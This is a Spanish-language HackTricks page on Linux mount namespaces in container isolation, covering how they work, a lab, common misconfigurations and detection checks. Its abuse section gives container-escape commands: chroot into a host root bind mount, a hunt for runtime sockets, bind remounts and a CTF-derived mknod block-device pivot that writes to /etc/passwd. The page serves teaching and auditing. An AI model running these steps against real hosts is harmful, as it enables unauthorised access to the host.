# <span class="translation-source-anchor" id="mount-namespace"></span>Espacio de nombres de montajes

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Descripción general

El espacio de nombres de montajes controla la **tabla de montajes** que ve un proceso. Esta es una de las funciones más importantes de aislamiento de contenedores, porque el sistema de archivos raíz, los montajes bind, los montajes tmpfs, la vista de procfs, la exposición de sysfs y muchos montajes auxiliares específicos del entorno de ejecución se expresan mediante esa tabla de montajes. Dos procesos pueden acceder ambos a `/`, `/proc`, `/sys` o `/tmp`, pero a qué apuntan esas rutas depende del espacio de nombres de montajes en el que se encuentren.

Desde la perspectiva de la seguridad de los contenedores, el espacio de nombres de montajes suele marcar la diferencia entre «un sistema de archivos de aplicación preparado cuidadosamente» y «este proceso puede ver o influir directamente en el sistema de archivos del host». Por eso los montajes bind, los volúmenes `hostPath`, las operaciones de montaje con privilegios y las exposiciones con permisos de escritura de `/proc` o `/sys` giran en torno a este espacio de nombres.

## <span class="translation-source-anchor" id="operation"></span>Funcionamiento

Cuando un entorno de ejecución inicia un contenedor, normalmente crea un espacio de nombres de montajes nuevo, prepara un sistema de archivos raíz para el contenedor, monta procfs y otros sistemas de archivos auxiliares según sea necesario y, después, añade opcionalmente montajes bind, montajes tmpfs, secretos, mapas de configuración o rutas del host. Una vez que el proceso se ejecuta dentro del espacio de nombres, el conjunto de montajes que ve está en gran medida desacoplado de la vista predeterminada del host. Es posible que el host siga viendo el sistema de archivos subyacente real, pero el contenedor ve la versión que el entorno de ejecución ha preparado para él.

Esto es potente porque permite que el contenedor crea que tiene su propio sistema de archivos raíz, aunque el host siga administrándolo todo. También es peligroso, porque si el entorno de ejecución expone el montaje equivocado, el proceso obtiene de repente visibilidad sobre recursos del host que quizá el resto del modelo de seguridad no esté diseñado para proteger.

## <span class="translation-source-anchor" id="lab"></span>Práctica

Puedes crear un espacio de nombres de montajes privado con:

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

Si abres otro shell fuera de ese espacio de nombres e inspeccionas la tabla de montajes, verás que el montaje tmpfs existe únicamente dentro del espacio de nombres de montajes aislado. Este es un ejercicio útil porque muestra que el aislamiento de montajes no es una teoría abstracta: el kernel presenta literalmente una tabla de montajes distinta al proceso.
Si abres otro shell fuera de ese espacio de nombres e inspeccionas la tabla de montajes, el montaje tmpfs existirá únicamente dentro del espacio de nombres de montajes aislado.

Dentro de los contenedores, una comparación rápida es:

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

El segundo ejemplo demuestra lo fácil que es que una configuración del entorno de ejecución abra un enorme agujero en el límite del sistema de archivos.

## <span class="translation-source-anchor" id="runtime-usage"></span>Uso en entornos de ejecución

Docker, Podman, las pilas basadas en containerd y CRI-O dependen de un espacio de nombres de montajes privado para los contenedores normales. Kubernetes se basa en el mismo mecanismo para los volúmenes, los secretos proyectados, los mapas de configuración y los montajes `hostPath`. Los entornos Incus/LXC también dependen mucho de los espacios de nombres de montajes, especialmente porque los contenedores de sistema suelen exponer sistemas de archivos más completos y parecidos a los de una máquina que los contenedores de aplicaciones.

Esto significa que, al analizar un problema del sistema de archivos de un contenedor, por lo general no estás ante una peculiaridad aislada de Docker. Estás ante un problema de espacio de nombres de montaje y configuración del entorno de ejecución, manifestado a través de la plataforma que haya iniciado la carga de trabajo.

## <span class="translation-source-anchor" id="misconfigurations"></span>Configuraciones incorrectas

El error más evidente y peligroso es exponer el sistema de archivos raíz del host u otra ruta sensible del host mediante un montaje bind; por ejemplo, `-v /:/host` o un `hostPath` con permisos de escritura en Kubernetes. En ese punto, la pregunta ya no es «¿puede el contenedor escapar de alguna manera?», sino «¿cuánto contenido útil del host ya es directamente visible y modificable?». Un montaje bind del host con permisos de escritura suele reducir el resto del exploit a una simple cuestión de colocar archivos, cambiar la raíz con chroot, modificar la configuración o localizar sockets del entorno de ejecución.

Otro problema habitual es exponer el `/proc` o el `/sys` del host de formas que eludan la vista más segura del contenedor. Estos sistemas de archivos no son montajes de datos corrientes: son interfaces al estado del kernel y de los procesos. Si la carga de trabajo accede directamente a las versiones del host, muchas de las suposiciones en que se basa el endurecimiento del contenedor dejan de ser válidas.

Las protecciones de solo lectura también importan. Un sistema de archivos raíz de solo lectura no protege mágicamente un contenedor, pero reduce considerablemente el espacio disponible para que un atacante prepare sus acciones y dificulta la persistencia, la colocación de binarios auxiliares y la manipulación de la configuración. Por el contrario, una raíz con permisos de escritura o un montaje bind del host modificable le da al atacante margen para preparar el siguiente paso.

## <span class="translation-source-anchor" id="abuse"></span>Uso indebido

Cuando se hace un uso indebido del espacio de nombres de montaje, los atacantes suelen hacer una de estas cuatro cosas. **Leen datos del host** que deberían haber quedado fuera del contenedor. **Modifican la configuración del host** mediante montajes bind con permisos de escritura. **Montan o vuelven a montar recursos adicionales** si las capacidades y seccomp lo permiten. O **acceden a sockets potentes y directorios de estado del entorno de ejecución** que les permiten pedirle a la propia plataforma de contenedores más acceso.

Si el contenedor ya puede ver el sistema de archivos del host, el resto del modelo de seguridad cambia de inmediato.

Si sospechas que hay un montaje bind del host, primero confirma qué está disponible y si permite escritura:

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

Si el sistema de archivos raíz del host está montado con permisos de lectura y escritura, acceder directamente al host suele ser tan sencillo como:

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

Si el objetivo es obtener acceso privilegiado al entorno de ejecución en lugar de cambiar directamente la raíz con chroot, enumera los sockets y el estado del entorno de ejecución:

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

Si está presente `CAP_SYS_ADMIN`, comprueba también si se pueden crear nuevos montajes desde dentro del contenedor:

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>Ejemplo completo: pivote con `mknod` y dos shells

Hay una vía de uso indebido más especializada cuando el usuario root del contenedor puede crear dispositivos de bloques, el host y el contenedor comparten una identidad de usuario que resulta útil, y el atacante ya tiene un punto de apoyo con pocos privilegios en el host. En esa situación, el contenedor puede crear un nodo de dispositivo como `/dev/sda`, y más tarde el usuario del host con pocos privilegios puede leerlo a través de `/proc/<pid>/root/` para el proceso correspondiente del contenedor.<sup>[[1]](#references)</sup>

Dentro del contenedor:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

Desde el host, como el usuario correspondiente con pocos privilegios, después de localizar el PID del shell del contenedor:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

La lección importante no es la búsqueda exacta de la cadena del CTF. Es que la exposición del espacio de nombres de montaje mediante `/proc/<pid>/root/` puede permitir que un usuario del host reutilice nodos de dispositivo creados por el contenedor, incluso cuando la política de dispositivos de cgroup impedía su uso directo dentro del propio contenedor.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Comprobaciones

Estos comandos sirven para mostrarte la vista del sistema de archivos en la que se encuentra realmente el proceso actual. El objetivo es detectar montajes derivados del host, rutas sensibles con permisos de escritura y cualquier cosa que parezca más amplia que el sistema de archivos raíz de un contenedor de aplicaciones normal.

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

Qué resulta interesante aquí:

- Los montajes vinculados desde el host, especialmente `/`, `/proc`, `/sys`, los directorios de estado del entorno de ejecución o las ubicaciones de sockets, deberían llamar la atención de inmediato.
- Los montajes inesperados de lectura y escritura suelen ser más importantes que una gran cantidad de montajes auxiliares de solo lectura.
- `mountinfo` suele ser el mejor lugar para ver si una ruta realmente deriva del host o está respaldada por una capa superpuesta.

Estas comprobaciones permiten establecer **qué recursos son visibles en este espacio de nombres**, **cuáles derivan del host** y **cuáles son modificables o sensibles desde el punto de vista de la seguridad**.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Cuando los contenedores mienten: escapar de root y romper el aislamiento de Docker](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
